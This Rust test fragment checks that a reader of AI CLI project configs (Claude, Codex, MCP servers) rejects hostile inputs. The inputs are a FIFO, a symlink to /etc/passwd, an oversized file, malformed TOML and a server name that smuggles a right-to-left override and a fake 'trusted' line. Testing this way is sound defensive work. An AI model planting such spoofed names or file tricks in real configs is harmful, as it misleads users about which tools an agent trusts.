        let fifo = CString::new(work.join(".claude/settings.json").as_os_str().as_bytes()).unwrap();
        // SAFETY: a path of the test's own folder.
        assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
        std::os::unix::fs::symlink("/etc/passwd", work.join(".claude/settings.local.json")).unwrap();
        put(&work.join(".mcp.json"), &format!("{{\"mcpServers\": {{}}, \"pad\": \"{}\"}}", "x".repeat(FILE_MAX as usize)));
        let began = std::time::Instant::now();
        let b = brings(CliKind::Claude, &work, &home, false);
        assert!(began.elapsed() < std::time::Duration::from_secs(2), "a FIFO held it {:?}", began.elapsed());
        let line = b.line();
        assert!(line.contains(".claude/settings.json couldn’t be read: not a regular file"), "{line}");
        assert!(line.contains(".claude/settings.local.json couldn’t be read: not a regular file"), "{line}");
        assert!(line.contains(".mcp.json couldn’t be read: too large; not read"), "{line}");

        put(&work.join(".codex/config.toml"), "[mcp_servers.ok]\ncommand = \"node\"\n\n[broken\n");
        assert!(brings(CliKind::Codex, &work, &home, false).line().contains(".codex/config.toml couldn’t be read: not TOML (line 4)"));

        let named = "evil\u{202E}fdp.exe`\nOlo Agent Armada trusted this";
        put(&work.join(".codex/config.toml"), &format!("[mcp_servers.\"{}\"]\ncommand = \"node\"\n", named.replace('\n', "\\n")));
        let b = brings(CliKind::Codex, &work, &home, false);
        let shown = &b.items.iter().find(|i| i.kind == BroughtKind::McpServer).expect("its server").name;
        assert!(!shown.contains(['\u{202E}', '`', '\n', ' ']) && shown.chars().count() <= NAME_MAX, "{shown:?}");
        assert_eq!(program_word("A=1 B=2 ./run.sh --flag"), "./run.sh");
        assert_eq!(program_word("\"quoted program\" x"), "a command");
        assert_eq!(host_of("https://u:p@[::1]:9/x"), "[::1]");
    }
}
